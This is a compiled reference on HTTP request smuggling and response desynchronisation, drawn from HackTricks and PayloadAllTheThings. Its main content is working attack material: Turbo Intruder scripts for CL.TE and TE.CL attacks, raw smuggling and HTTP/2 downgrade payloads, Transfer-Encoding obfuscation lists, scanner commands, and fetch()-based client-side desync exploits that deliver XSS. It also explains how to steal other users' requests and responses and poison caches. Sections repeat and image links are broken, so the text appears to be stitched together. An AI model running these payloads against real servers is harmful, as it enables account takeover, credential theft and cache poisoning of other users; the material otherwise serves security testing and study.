If both requests map to the same cache key (`/api/data`), one tenant can poison content for another. If the origin reflects the `Host` header in redirects, CORS, HTML, or script URLs, a low-value Host reflection can become **cross-user stored cache poisoning**. When reviewing caches, confirm that the key includes at least: - `Host` / virtual host identity - scheme (`http` vs `https`) when behavior differs - port when multiple applications share the same cache namespace

> Source: HackTricks

---

## CL.TE

From [https://hipotermia.pw/bb/http-desync-idor](https://hipotermia.pw/bb/http-desync-idor)

```python
def queueRequests(target, wordlists): engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=5, requestsPerConnection=1, resumeSSL=False, timeout=10, pipeline=False, maxRetriesPerRequest=0, engine=Engine.THREADED, ) engine.start() attack = '''POST / HTTP/1.1 Transfer-Encoding: chunked Host: xxx.com Content-Length: 35 Foo: bar 0 GET /admin7 HTTP/1.1 X-Foo: k''' engine.queue(attack) victim = '''GET / HTTP/1.1 Host: xxx.com ''' for i in range(14): engine.queue(victim) time.sleep(0.05) def handleResponse(req, interesting): table.add(req)
```

> Source: HackTricks

---

## TE.CL

From: [https://hipotermia.pw/bb/http-desync-account-takeover](https://hipotermia.pw/bb/http-desync-account-takeover)

```python
def queueRequests(target, wordlists): engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=5, requestsPerConnection=1, resumeSSL=False, timeout=10, pipeline=False, maxRetriesPerRequest=0, engine=Engine.THREADED, ) engine.start() attack = '''POST / HTTP/1.1 Host: xxx.com Content-Length: 4 Transfer-Encoding : chunked 46 POST /nothing HTTP/1.1 Host: xxx.com Content-Length: 15 kk 0 ''' engine.queue(attack) victim = '''GET / HTTP/1.1 Host: xxx.com ''' for i in range(14): engine.queue(victim) time.sleep(0.05) def handleResponse(req, interesting): table.add(req)
```

> Source: HackTricks

---

## What is

This vulnerability occurs when a **desynchronization** between a **front-end proxy** and a **back-end server** lets an attacker send an HTTP message that the front end interprets as **one request** but the back end interprets as **two requests**. The injected bytes can then alter how the back end processes the next user's request.

> Source: HackTricks

---

## Particularities

Remember that in HTTP **a new line character is composed by 2 bytes:** - **Content-Length**: This header uses a **decimal number** to indicate the **number** of **bytes** of the **body** of the request. The body is expected to end in the last character, **a new line is not needed in the end of the request**. - **Transfer-Encoding:** This header uses in the **body** an **hexadecimal number** to indicate the **number** of **bytes** of the **next chunk**. The **chunk** must **end** with a **new line** but this new line **isn't counted** by the length indicator. This transfer method must end with a **chunk of size 0 followed by 2 new lines**: `0` - **Connection**: Based on my experience it's recommended to use **`Connection: keep-alive`** on the first request of the request Smuggling.

> Source: HackTricks

---

## Reality

The **front end** (a load balancer or reverse proxy) processes one of the _**Content-Length**_ or _**Transfer-Encoding**_ headers while the **back end** processes the other, causing a **desynchronization** between the two systems.\ This could be very critical as **an attacker will be able to send one request** to the reverse proxy that will be **interpreted** by the **back-end** server **as 2 different requests**. The **danger** of this technique resides in the fact the **back-end** server **will interpret** the **2nd request injected** as if it **came from the next client** and the **real request** of that client will be **part** of the **injected request**.

> Source: HackTricks

---

## Theory

[**RFC Specification (2161)**](https://tools.ietf.org/html/rfc2616) > If a message is received with both a Transfer-Encoding header field and a Content-Length header field, the latter MUST be ignored. **Content-Length** > The Content-Length entity header indicates the size of the entity-body, in bytes, sent to the recipient. **Transfer-Encoding: chunked** > The Transfer-Encoding header specifies the form of encoding used to safely transfer the payload body to the user.\ > Chunked means that large data is sent in a series of chunks

> Source: HackTricks

---

## Visible - Hidden

… roduced `400, Server: awselb/2.0`, whereas `Host : foo/bar` produced `400, Server: Microsoft-HTTPAPI/2.0`, indicating that the latter request reached the back end. This is a hidden-visible (H-V) case. Note that this situation is not corrected in the AWS, but it can be prevented setting `routing.http.drop_invalid_header_fields.enabled` and `routing.http.desync_mitigation_mode = strictest`.

> Source: HackTricks

---

## Browser HTTP Request Smuggling

Browser-powered desynchronization, also called client-side request smuggling, uses a victim's browser to place a misframed request on a persistent connection. A subsequent request can then be interpreted out of sync by the server. Unlike classic front-end/back-end (FE/BE) request smuggling, the payload is constrained to syntax a browser can send.

> Source: HackTricks

---

## Request Smuggling in HTTP/2 Downgrades

HTTP/2 is generally considered immune to classic request-smuggling because the length of each DATA frame is explicit. **That protection disappears as soon as a front-end proxy “downgrades” the request to HTTP/1.x before forwarding it to a back-end**. The moment two different parsers (the HTTP/2 front-end and the HTTP/1 back-end) try to agree on where one request ends and the next begins, all the old desync tricks come back – plus a few HTTP/2-only injection gadgets. Recent desync research reached the same conclusion from the defensive side: **HTTP/2 at the edge does not save you if the proxy still speaks HTTP/1.1 upstream**. The downgrade boundary is the attack surface.

> Source: HackTricks

---

## Modern downgrade-only injection gadgets

Many modern front-ends already strip a literal `transfer-encoding: chunked` header. Recent findings often work by **manufacturing dangerous HTTP/1.1 bytes during the downgrade itself** rather than sending them as a normal header.

> Source: HackTricks

---

## CRLF / LF injection in header values

HTTP/2 field values are binary. If the downgrade code fails to sanitize `\r\n` — or even a bare `\n` — you can often synthesize a backend-only header:

```http
:method: POST :path: / :authority: example.com foo: bar\r\ntransfer-encoding: chunked 0 GET /admin HTTP/1.1 Host: example.com
```

The edge sees a legal-ish HTTP/2 header block; the back-end receives a fresh `Transfer-Encoding` header and starts parsing the body as chunked. The same trick can be used to inject `content-length: 0`, terminate the header section early, or split one downgraded request into two.

> Source: HackTricks

---

## Header-name injection

Some vendors fixed newline injection in **values** but forgot to validate **names**. If the downgrade code accepts spaces, colons, or other non-HTTP/1.1-safe bytes in a header name, the generated HTTP/1.1 request can contain multiple backend-visible header lines. This is a common way to re-introduce `transfer-encoding` after a partial hotfix.

> Source: HackTricks

---

## Pseudo-header / request-line injection

A buggy mapper that copies `:method`, `:path`, `:authority`, or `:scheme` into the HTTP/1.1 request line without strict validation can let you: * inject a full secondary request line, * supply an ambiguous host or path, * prepend a URL prefix that changes routing, cache keys, or SSRF targets. If a literal `TE` header is blocked but pseudo-headers are not normalized before downgrade, this is the next place to look.

> Source: HackTricks

---

## Related but distinct: h2c smuggling (clear-text upgrades)

This is not a CL/TE downgrade bug, but during the same assessment you should also test whether the edge forwards the HTTP/1.1 `Upgrade: h2c` header to a back-end that supports clear-text HTTP/2. If it does, you may be able to tunnel *raw* HTTP/2 frames through an edge that only validated the initial HTTP/1.1 request. Key requirements: * Edge forwards **both** `Connection: Upgrade` and `Upgrade: h2c` unchanged. * Origin upgrades to HTTP/2 and keeps the connection-reuse semantics that enable request queueing or direct internal access. For proxy-specific quirks and tunnel-focused payloads, see [Upgrade Header Smuggling](../h2c-smuggling.md).

> Source: HackTricks

---

## Tooling

* **Burp Request Smuggler** – since **v3.0 (2025)** it includes parser-discrepancy detection plus HTTP/2 tunnelling / header-injection probes. Enable **HTTP/2 probing** and ALPN override when hunting hidden H2 support. * [**http2smugl**](https://github.com/neex/http2smugl) – purpose-built H2→H1 detector and raw requester. The `request` subcommand accepts escaped bytes such as `\r`, `\n`, and `\x3a`, which is handy when normal clients refuse malformed headers:

```bash
go install github.com/neex/http2smugl@latest http2smugl detect https://target
```

* [**SmuggleFuzz**](https://github.com/Moopinger/smugglefuzz) – fast downgrade scanner with customizable gadget lists and an explicit confirm mode:

```bash
go install github.com/moopinger/smugglefuzz@latest smugglefuzz scan -u https://target --confirm
```

* **h2cSmuggler** – Python PoC by Bishop Fox to automate the clear-text upgrade attack:

```bash
python3 h2csmuggler.py -u https://target -x 'GET /admin HTTP/1.1\r\nHost: target\r\n\r\n'
```

* **curl** / **hyper** – useful for quick ALPN checks and for replaying handcrafted HTTP/2 payloads: `curl --http2-prior-knowledge -X POST --data-binary @payload.raw https://target`

> Source: HackTricks

---

## Two dominant primitive classes

| Variant | Front-end length | Back-end length | Typical payload | |---------|-----------------|-----------------|-----------------| | **H2.TE** | HTTP/2 frame | `Transfer-Encoding: chunked` | Embed an extra chunked message body whose final `0\r\n\r\n` is *not* sent, so the back-end waits for the attacker-supplied “next” request. | | **H2.CL** | HTTP/2 frame | `Content-Length` | Send a *smaller* CL than the real body, or inject `content-length: 0` during downgrade, so the back-end reads past the boundary into the following request. | > These are identical in spirit to classic TE.CL / CL.TE, just with HTTP/2 replacing one of the parsers.

> Source: HackTricks

---

## Capturing other users' requests <a href="#capturing-other-users-requests" id="capturing-other-users-requests"></a>

As with HTTP Request Smuggling known payloads, you can **steal the victims request** with one important difference: In this case you just need the **send content to be reflected in the response**, **no persistent storage** is needed. First, the attacker send a payload containing a **final POST request with the reflected parameter** at the end and a large Content-Length .png>) Then, once the **initial request** (blue) was **processed** and **while** the **sleepy** one is being processed (yellow) the **next request that arrives from a victim** is going to be **appended in the queue just after the reflected parameter**: .png>) Then, the **victim** will **receive** the **response to the sleepy** request and if in the meantime the **attacker** **sent** **another** **request**, the **response from the reflected content request will be sent to him**.

> Source: HackTricks

---

## HTTP Request Queue Desynchronisation

First of all, this technique **abuses a HTTP Request Smuggling vulnerability**, so you need to know what that is: The **main** **difference** between this technique and a common HTTP Request smuggling is that **instead** of **attacking** the **request** of the **victim** **by adding a prefix to it**, we are going to **leak or modify the response the victim receives**. This is done by, instead of sending 1 request and a half to abuse the HTTP Request smuggling, **send 2 complete requests to desynchronise the proxies responses queue**. This is because we are going to be able to **desynchronise the response queue** so the **response** from the **legit** **request** of the **victim is sent to the attacker**, or by **injecting attackers controlled content in the response to the victim**.

> Source: HackTricks

---

## Exploit Organisation

As explained previously, in order to abuse this technique, it's needed that the **first smuggled message** into the server **requires a lot of time to be processed**. This **time consuming request is enough** if we just want to **try to steal the victims response.** But if you want to perform a more complex exploit this will be a common structure for the exploit. First of all the **initial** request abusing **HTTP** **Request** **smuggling**, then the **time consuming request** and then **1 or more payload requests** that whose responses will be sent to the victims.

> Source: HackTricks

---

## HTTP Pipeline Desync

HTTP/1.1 allows to ask for **different resources without needing to wait for previous ones**. Therefore, if there is a **proxy** in the **middle**, it's the proxies task to **maintain a synchronised match of requests sent to the backend and responses coming from it**. However, there is a problem desynchronising the responses queue. If an attacker send a HTTP Response smuggling attack and the responses to the **initial request and the smuggled one are responded immediately**, the smuggled response won't be inserted inside the queue of the victim response but will **just be discarded as an error**. .png>) Therefore, it's needed that the **smuggled** **request** **takes more time to be processed** inside the back-end server. Therefore, by the time the smuggled request is processed, the communication with the attacker will be over. If in this specific situation a **victim has sent a request** and the **smuggled request is responded before** the legitimate request, the **smuggled response will be sent to the victim**. Therefore, the attacker will be **controlling the request "performed" by the victim**. Moreover, is the **attacker then perform a request** and the **legitimate …

> Source: HackTricks

---

## Modern testing notes

A common pitfall when testing this nowadays is to confuse **real response queue poisoning** with harmless **client-side pipelining / connection reuse artifacts**. If your PoC only works with `requestsPerConnection > 1`, Repeater groups over a single socket, or explicit connection reuse, re-test with connection reuse disabled before claiming a server-side desync. Otherwise you may have only desynchronised **your client** from the server, not the front-end from the back-end. Legitimate reuse-required cases still exist: **connection-locked request smuggling**, **connection-state attacks**, and **client-side desync**. A good confirmation trick is to retry the same primitive over an HTTP/2 downgrade path and look for a **nested HTTP/1 response** inside a single response. If you can do that, you are likely looking at a real parser discrepancy instead of a pure pipelining illusion. For the generic methodology and browser-powered variants, check [the main HTTP request smuggling page](http-request-smuggling/README.md) and [Browser HTTP Request Smuggling](http-request-smuggling/browser-http-request-smuggling.md).

> Source: HackTricks

---

## Multiple Nested Injections

Another **interesting difference** with common **HTTP Request Smuggling** is that, in a common smuggling attack, the **goal** is to **modify the beginning of the victims request** so it perform an unexpected action. In a **HTTP Response smuggling attack**, as you are **sending full requests**, you can **inject in one payload tens of responses** that will be **desynchronising tens of users** that will be **receiving** the **injected** **responses**. Apart from being able to **distribute more easily tens of exploits** across legitimate users, this could also be used to cause a **DoS** in the server.

> Source: HackTricks

---

## New response-side discrepancies worth testing (2024-2025)

Recent research shows that response desync is **not limited to HEAD-only tricks**. When auditing modern stacks, also test response translation layers and not just classic CL.TE / TE.CL ambiguities in requests: - **Response TE.CL / dechunk-vs-length mismatches**: one hop dechunks a backend response or strips `Transfer-Encoding`, while another hop still trusts `Content-Length`. This can transform backend bytes into a forged follow-up response. - **Response-order bugs**: some multi-endpoint frameworks can map responses to the wrong request even without a textbook CL.TE primitive, enabling **response stealing**. - **CGI / gateway conversion issues**: when a CGI/FastCGI/uWSGI-style gateway converts backend output into HTTP, headers emitted by the CGI response can leak into the final HTTP response and create fresh response-side desync gadgets. From an offensive point of view, this means it is worth testing **legacy methods** (`HEAD`, `TRACE`), **response rewriting intermediaries**, and **CGI/proxy adapters** even when the classic request-side smuggling checks look clean.

> Source: HackTricks

---

## Response Desynchronisation

Up to this point, we have learned how to abuse HTTP Request Smuggling attacks to **control** the **request** **whose** **response** a **client** is going to **receive** and how you can then **steal the response that was meant for the victim**. But it's still possible to **desynchronise even** more the responses. There are interesting requests like **HEAD** request that are specified to not have **any content inside the responses body** and that should (must) **contain the Content-Length** of the request like **if it was a GET request**. Therefore, if an attacker **injects** a **HEAD** request, like in this images: .png>) Then, **once the blue one is responded to the attacker**, the next victims request is going to be introduced in the queue: .png>) Then, the **victim** will **receive** the **response** from the **HEAD** request, which is **going to contain a Content-Length but no content at all**. Therefore, the proxy **won't send this response** to the victim, but will **wait** for some **content**, which actually is going to be **response to the yellow request** (also injected by the attacker): .png>)

> Source: HackTricks

---

## Cache Poisoning

Abusing the previously commented response desynchronisation Content Confusion attack, i**f the cache stores the response to the request performed by the victim and this response is an injected one causing a XSS, then the cache is poisoned**. Malicious request containing the XSS payload: .png>) Malicious response to the victim that contains the header that indicates to the cache to store the response: .png>) > [!WARNING] > Note that in this case if the **"victim" is the attacker** he can now perform **cache poisoning in arbitrary URLs** as he can **control the URL that is going to be cached** with the malicious response.

> Source: HackTricks

---

## Content Confusion

Following the previous example, knowing that you can **control the body** of the request whose response is going to receive the victim and that a **HEAD** **response** usually contains in its headers the **Content-Type and the Content-Length**, you can **send a request like the following** one to **cause XSS** in the victim without the page being vulnerable to XSS: .png>)

> Source: HackTricks

---

## Response Splitting

The **goal** of this attack is to abuse again the **response** **desynchronisation** in order to **make the proxy send a 100% attacker generated response**. In order to achieve this, the attacker needs to find an endpoint of the web application that is **reflecting some values inside the response** and **know the content length of the HEAD response**. He will send a **exploit** like: .png>) After the first request is resolved and sent back to the attacker, the **victims request is added into the queue**: .png>) The victim will receive as response the **HEAD response + the content of the second request response (containing part of the reflected data):** .png>) However, note how the **reflected data had a size according to the Content-Length** of the **HEAD** response that **generated a valid HTTP response in the response queue**. Therefore, the **next request of the second victim** will be **receiving** as **response something completely crafted by the attacker**. As the response is completely crafted by the attacker he can also **make the proxy cache the response**.

> Source: HackTricks

---

## Web Cache Deception

This attack is similar to the previous one, but **instead of injecting a payload inside the cache, the attacker will be caching victim information inside of the cache:** .png>)

> Source: HackTricks

---

## Tooling notes

- **Burp HTTP Request Smuggler** remains the most practical day-to-day option to probe these bugs, especially when you need to chain a desync into response stealing or cache poisoning. - If you are reviewing implementations from source code, **gray-box differential fuzzing** is now practical enough to find discrepancies in **HTTP requests, HTTP responses, and CGI responses**, not only in front-end request parsing.

> Source: HackTricks

---

## Request Smuggling

> HTTP Request smuggling occurs when multiple "things" process a request, but differ on how they determine where the request starts/ends. This disagreement can be used to interfere with another user's request/response or to bypass security controls. It normally occurs due to prioritising different HTTP headers (Content-Length vs Transfer-Encoding), differences in handling malformed headers (eg whether to ignore headers with unexpected whitespace), due to downgrading requests from a newer protocol, or due to differences in when a partial request has timed out and should be discarded.

> Source: PayloadAllTheThings

---

## Client-Side Desync

On some paths, servers don't expect POST requests, and will treat them as simple GET requests, ignoring the payload, eg: ```ps1 POST / HTTP/1.1 Host: www.example.com Content-Length: 37 GET / HTTP/1.1 Host: www.example.com ``` could be treated as two requests when it should only be one. When the backend server responds twice, the frontend server will assume only the first response is related to this request. To exploit this, an attacker can use JavaScript to trigger their victim to send a POST to the vulnerable site: ```javascript fetch('https://www.example.com/', {method: 'POST', body: "GET / HTTP/1.1\r\nHost: www.example.com", mode: 'no-cors', credentials: 'include'} ) ``` This could be used to: * get the vulnerable site to store a victim's credentials somewhere the attacker can access it * get the victim to send an exploit to a site (eg for internal sites the attacker cannot access, or to make it harder to attribute the attack) * to get the victim to run arbitrary JavaScript as if it were from the site **Example**: ```javascript fetch('https://www.example.com/redirect', { method: 'POST', body: `HEAD /404/ HTTP/1.1\r\nHost: www.example.com\r\n\r\nGET …
```

> Source: PayloadAllTheThings

---

## HTTP/2 Request Smuggling

HTTP/2 request smuggling can occur if a machine converts your HTTP/2 request to HTTP/1.1, and you can smuggle an invalid content-length header, transfer-encoding header or new lines (CRLF) into the translated request. HTTP/2 request smuggling can also occur in a GET request, if you can hide an HTTP/1.1 request inside an HTTP/2 header

```ps1
:method GET :path / :authority www.example.com header ignored\r\n\r\nGET / HTTP/1.1\r\nHost: www.example.com
```

> Source: PayloadAllTheThings

---

## CL.TE Vulnerabilities

> The front-end server uses the Content-Length header and the back-end server uses the Transfer-Encoding header.

```powershell
POST / HTTP/1.1 Host: vulnerable-website.com Content-Length: 13 Transfer-Encoding: chunked 0 SMUGGLED
```

Example:

```powershell
POST / HTTP/1.1 Host: domain.example.com Connection: keep-alive Content-Type: application/x-www-form-urlencoded Content-Length: 6 Transfer-Encoding: chunked 0 G
```

> Source: PayloadAllTheThings

---

## TE.CL Vulnerabilities

> The front-end server uses the Transfer-Encoding header and the back-end server uses the Content-Length header.

```powershell
POST / HTTP/1.1 Host: vulnerable-website.com Content-Length: 3 Transfer-Encoding: chunked 8 SMUGGLED 0
```

Example:

```powershell
POST / HTTP/1.1 Host: domain.example.com User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/73.0.3683.86 Content-Length: 4 Connection: close Content-Type: application/x-www-form-urlencoded Accept-Encoding: gzip, deflate 5c GPOST / HTTP/1.1 Content-Type: application/x-www-form-urlencoded Content-Length: 15 x=1 0
```

:warning: To send this request using Burp Repeater, you will first need to go to the Repeater menu and ensure that the "Update Content-Length" option is unchecked.You need to include the trailing sequence `\r\n\r\n` following the final 0.

> Source: PayloadAllTheThings

---

## TE.TE Vulnerabilities

> The front-end and back-end servers both support the Transfer-Encoding header, but one of the servers can be induced not to process it by obfuscating the header in some way.

```powershell
Transfer-Encoding: xchunked Transfer-Encoding : chunked Transfer-Encoding: chunked Transfer-Encoding: x Transfer-Encoding:[tab]chunked [space]Transfer-Encoding: chunked X: X[\n]Transfer-Encoding: chunked Transfer-Encoding : chunked
```

> Source: PayloadAllTheThings

---

## Tools

* [bappstore/HTTP Request Smuggler](https://portswigger.net/bappstore/aaaa60ef945341e8a450217a54a11646) - An extension for Burp Suite designed to help you launch HTTP Request Smuggling attacks
* [defparam/Smuggler](https://github.com/defparam/smuggler) - An HTTP Request Smuggling / Desync testing tool written in Python 3
* [dhmosfunk/simple-http-smuggler-generator](https://github.com/dhmosfunk/simple-http-smuggler-generator) - This tool is developed for burp suite practitioner certificate exam and HTTP Request Smuggling labs.

---

## Methodology

If you want to exploit HTTP Requests Smuggling manually you will face some problems especially in TE.CL vulnerability you have to calculate the chunk size for the second request(malicious request) as PortSwigger suggests `Manually fixing the length fields in request smuggling attacks can be tricky.`.

---

## Methodology — CL.TE Vulnerabilities

> The front-end server uses the Content-Length header and the back-end server uses the Transfer-Encoding header.

```powershell
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

Example:

```powershell
POST / HTTP/1.1
Host: domain.example.com
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

---

## Methodology — TE.TE Vulnerabilities

> The front-end and back-end servers both support the Transfer-Encoding header, but one of the servers can be induced not to process it by obfuscating the header in some way.

```powershell
Transfer-Encoding: xchunked
Transfer-Encoding : chunked
Transfer-Encoding: chunked
Transfer-Encoding: x
Transfer-Encoding:[tab]chunked
[space]Transfer-Encoding: chunked
X: X[\n]Transfer-Encoding: chunked
Transfer-Encoding
: chunked
```

---

## Client-Side Desync

On some paths, servers don't expect POST requests, and will treat them as simple GET requests, ignoring the payload, eg:

```ps1
POST / HTTP/1.1
Host: www.example.com
Content-Length: 37

GET / HTTP/1.1
Host: www.example.com
```

could be treated as two requests when it should only be one. When the backend server responds twice, the frontend server will assume only the first response is related to this request.

To exploit this, an attacker can use JavaScript to trigger their victim to send a POST to the vulnerable site:

```javascript
fetch('https://www.example.com/', {method: 'POST', body: "GET / HTTP/1.1\r\nHost: www.example.com", mode: 'no-cors', credentials: 'include'} )
```

This could be used to:

* get the vulnerable site to store a victim's credentials somewhere the attacker can access it
* get the victim to send an exploit to a site (eg for internal sites the attacker cannot access, or to make it harder to attribute the attack)
* to get the victim to run arbitrary JavaScript as if it were from the site

**Example**:

```javascript
fetch('https://www.example.com/redirect', {
    method: 'POST',
        body: `HEAD /404/ HTTP/1.1\r\nHost: www.example.com\r\n\r\nGET /x?x=<script>alert(1)</script> HTTP/1.1\r\nX: Y`,
        credentials: 'include',
        mode: 'cors' // throw an error instead of following redirect
}).catch(() => {
        location = 'https://www.example.com/'
})
```

This script tells the victim browser to send a `POST` request to `www.example.com/redirect`. That returns a redirect which is blocked by CORS, and causes the browser to execute the catch block, by going to `www.example.com`.

`www.example.com` now incorrectly processes the `HEAD` request in the `POST`'s body, instead of the browser's `GET` request, and returns 404 not found with a content-length, before replying to the next misinterpreted third (`GET /x?x=<script>...`) request and finally the browser's actual `GET` request.
Since the browser only sent one request, it accepts the response to the `HEAD` request as the response to its `GET` request and interprets the third and fourth responses as the body of the response, and thus executes the attacker's script.

---

## What is — Reality

The **front end** (a load balancer or reverse proxy) processes one of the _**Content-Length**_ or _**Transfer-Encoding**_ headers while the **back end** processes the other, causing a **desynchronization** between the two systems.\
This could be very critical as **an attacker will be able to send one request** to the reverse proxy that will be **interpreted** by the **back-end** server **as 2 different requests**. The **danger** of this technique resides in the fact the **back-end** server **will interpret** the **2nd request injected** as if it **came from the next client** and the **real request** of that client will be **part** of the **injected request**.

---

## What is — Visible - Hidden

HTTP/1.1 commonly carries multiple requests over the same persistent TCP connection. A parsing discrepancy between systems on that connection can make one transmitted request appear as two or more requests to the final back end or an intermediary.

**[This research](https://portswigger.net/research/http1-must-die)** proposes ways to detect desynchronization behavior that WAFs may miss. Its visible-versus-hidden model looks for response discrepancies caused by differential parsing without immediately exploiting cross-user impact.

For example, compare a normal `Host` header with a space-prefixed ` host` header. If the back end rejects the latter value while the front end ignores the malformed header, the differing interpretations are a strong desynchronization signal.

This would be a **Hidden-Visible discrepancy**.

If the front-end would have taken into account the " host" header but the front-end didn't, this could have been a **Visible-Hidden** situation.

This technique revealed discrepancies between AWS ALB and IIS: `Host: foo/bar` produced `400, Server: awselb/2.0`, whereas `Host : foo/bar` produced `400, Server: Microsoft-HTTPAPI/2.0`, indicating that the latter request reached the back end. This is a hidden-visible (H-V) case.

Note that this situation is not corrected in the AWS, but it can be prevented setting `routing.http.drop_invalid_header_fields.enabled` and `routing.http.desync_mitigation_mode = strictest`.

---

## Basic Examples — Basic Examples of Vulnerability Types

| Type | Front end uses | Back end uses | Result |
| --- | --- | --- | --- |
| **CL.TE** | `Content-Length` | `Transfer-Encoding` | The back end treats bytes left after its terminating chunk as the start of the next request. |
| **TE.CL** | `Transfer-Encoding` | `Content-Length` | The back end consumes only the length it trusts and leaves the remaining bytes queued. |
| **TE.TE** | `Transfer-Encoding` | Obfuscated or differently parsed `Transfer-Encoding` | One hop ignores or interprets an obfuscated TE header differently, reducing the case to CL.TE or TE.CL behavior. |

These labels describe which framing rule each hop trusts; the concrete requests below show how the disagreement is constructed.

> [!TIP]
> To the previous table you should add the TE.0 technique, like CL.0 technique but using Transfer Encoding.

#### CL.TE Vulnerability (Content-Length used by Front-End, Transfer-Encoding used by Back-End)

- **Front-End (CL):** Processes the request based on the `Content-Length` header.
- **Back-End (TE):** Processes the request based on the `Transfer-Encoding` header.
- **Attack Scenario:**

  - The attacker sends a request where the `Content-Length` header's value does not match the actual content length.
  - The front-end server forwards the entire request to the back-end, based on the `Content-Length` value.
  - The back-end server processes the request as chunked due to the `Transfer-Encoding: chunked` header, interpreting the remaining data as a separate, subsequent request.
  - **Example:**

    ```
    POST / HTTP/1.1
    Host: vulnerable-website.com
    Content-Length: 30
    Connection: keep-alive
    Transfer-Encoding: chunked

    0

    GET /404 HTTP/1.1
    Foo: x
    ```

#### TE.CL Vulnerability (Transfer-Encoding used by Front-End, Content-Length used by Back-End)

- **Front-End (TE):** Processes the request based on the `Transfer-Encoding` header.
- **Back-End (CL):** Processes the request based on the `Content-Length` header.
- **Attack Scenario:**

  - The attacker sends a chunked request where the chunk size (`7b`) and actual content length (`Content-Length: 4`) do not align.
  - The front-end server, honoring `Transfer-Encoding`, forwards the entire request to the back-end.
  - The back-end server, respecting `Content-Length`, processes only the initial part of the request (`7b` bytes), leaving the rest as part of an unintended subsequent request.
  - **Example:**

    ```
    POST / HTTP/1.1
    Host: vulnerable-website.com
    Content-Length: 4
    Connection: keep-alive
    Transfer-Encoding: chunked

    7b
    GET /404 HTTP/1.1
    Host: vulnerable-website.com
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 30

    x=
    0

    ```

#### TE.TE Vulnerability (Transfer-Encoding used by both, with obfuscation)

- **Servers:** Both support `Transfer-Encoding`, but one can be tricked into ignoring it via obfuscation.
- **Attack Scenario:**

  - The attacker sends a request with obfuscated `Transfer-Encoding` headers.
  - Depending on which server (front-end or back-end) fails to recognize the obfuscation, a CL.TE or TE.CL vulnerability may be exploited.
  - The unprocessed part of the request, as seen by one of the servers, becomes part of a subsequent request, leading to smuggling.
  - **Example:**

    ```
    POST / HTTP/1.1
    Host: vulnerable-website.com
    Transfer-Encoding: xchunked
    Transfer-Encoding : chunked
    Transfer-Encoding: chunked
    Transfer-Encoding: x
    Transfer-Encoding: chunked
    Transfer-Encoding: x
    Transfer-Encoding:[tab]chunked
    [space]Transfer-Encoding: chunked
    X: X[\n]Transfer-Encoding: chunked

    Transfer-Encoding
    : chunked
    ```

#### **CL.CL Scenario (Content-Length used by both Front-End and Back-End)**

- Both servers process the request based solely on the `Content-Length` header.
- This scenario typically does not lead to smuggling, as there's alignment in how both servers interpret the request length.
- **Example:**

  ```
  POST / HTTP/1.1
  Host: vulnerable-website.com
  Content-Length: 16
  Connection: keep-alive

  Normal Request
  ```

#### **CL.0 Scenario**

- Refers to scenarios where the `Content-Length` header is present and has a value other than zero, indicating that the request body has content. The back-end ignores the `Content-Length` header (which is treated as 0), but the front-end parses it.
- It's crucial in understanding and crafting smuggling attacks, as it influences how servers determine the end of a request.
- **Example:**

  ```
  POST / HTTP/1.1
  Host: vulnerable-website.com
  Content-Length: 16
  Connection: keep-alive

  Non-Empty Body
  ```

#### TE.0 Scenario

- Like the previous one but using TE
- Technique [reported here](https://www.bugcrowd.com/blog/unveiling-te-0-http-request-smuggling-discovering-a-critical-vulnerability-in-thousands-of-google-cloud-websites/)
- **Example**:

```
OPTIONS / HTTP/1.1
Host: {HOST}
Accept-Encoding: gzip, deflate, br
Accept: */*
Accept-Language: en-US;q=0.9,en;q=0.8
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.6312.122 Safari/537.36
Transfer-Encoding: chunked
Connection: keep-alive

50
GET <http://our-collaborator-server/> HTTP/1.1
x: X
0
EMPTY_LINE_HERE
EMPTY_LINE_HERE
```

#### `0.CL` Scenario

In a `0.CL` sitation a request is send with a Content-Length like:

```
GET /Logon HTTP/1.1
Host: <redacted>
Content-Length:
 7

GET /404 HTTP/1.1
X: Y
```

And the front-end doesn't take the `Content-Length` into account so it only sends the first request to the backend (until the 7 in the example). However, the backend sees the `Content-Length` and waits for a body that never arrives cause the front-end is already waiting for the response.

However, if there is a request that it's possible to send to the backend that is responded before receiving the body of the request, this deadlock won't occure. In IIS for example this happen sending requests to forbidden words like `/con` (check the [documentation](https://learn.microsoft.com/en-us/windows/win32/fileio/naming-a-file)), this way, the initial request will be responded directly and the second requets will contain the request of the victim like:

```
GET / HTTP/1.1
X: yGET /victim HTTP/1.1
Host: <redacted>
```

This is useful to cause a desync, but it won't have any impact until now.

However, the post offers a solution for this by converting a **[0.CL attack into a CL.0 with a double desync](https://portswigger.net/research/http1-must-die)**.

#### Emerging trigger families (2026)

Recent large-scale desync research produced several reusable **non-classic triggers** worth testing in addition to CL.TE / TE.CL / TE.0:

- **HTTP/1.0 + `Transfer-Encoding`**: some chains change framing as soon as `Transfer-Encoding` exists, even when the value is not `chunked`. `Transfer-Encoding: gzip` was enough to trigger CL.0-style desyncs because one hop still honored `Content-Length` while another treated the HTTP/1.0 message as faulty framed.
- **Response-only semantics inside requests**: `Content-Type: multipart/byteranges` can behave like a CL.0 trigger when one component reuses response-side multipart logic and effectively treats the request as bodyless while another still honors `Content-Length`. This generalizes into **Shared-Parser Confusion**: also test response-oriented features such as `Location`, `Set-Cookie`, `Range`, cache invalidation, and CONNECT tunnel state changes inside requests.
- **Dual-matching `Content-Length`**: some servers treat **any duplicate `Content-Length`** as “no body”, even when both values are identical, valid, and exactly match the body size. Another hop may accept the shared length, creating a CL.0-like desync with otherwise clean framing. Whitespace-prefixed / obs-fold-like placement of the second header is worth testing too.
- **CONNECT tunnel confusion**: after a successful `CONNECT`, trailing bytes from the CONNECT request can prefix the next request (for example `XGET ...`). This is mainly interesting behind front-ends that forward CONNECT upstream.

Minimal dual-matching probe:

```http
GET / HTTP/1.1
Host: target
Content-Length: 28
Content-Length: 28

GET /x HTTP/5.1
X: X
```

A later victim request receiving `505 HTTP Version Not Supported` is a strong sign that the embedded request crossed a boundary.

#### Breaking the web server

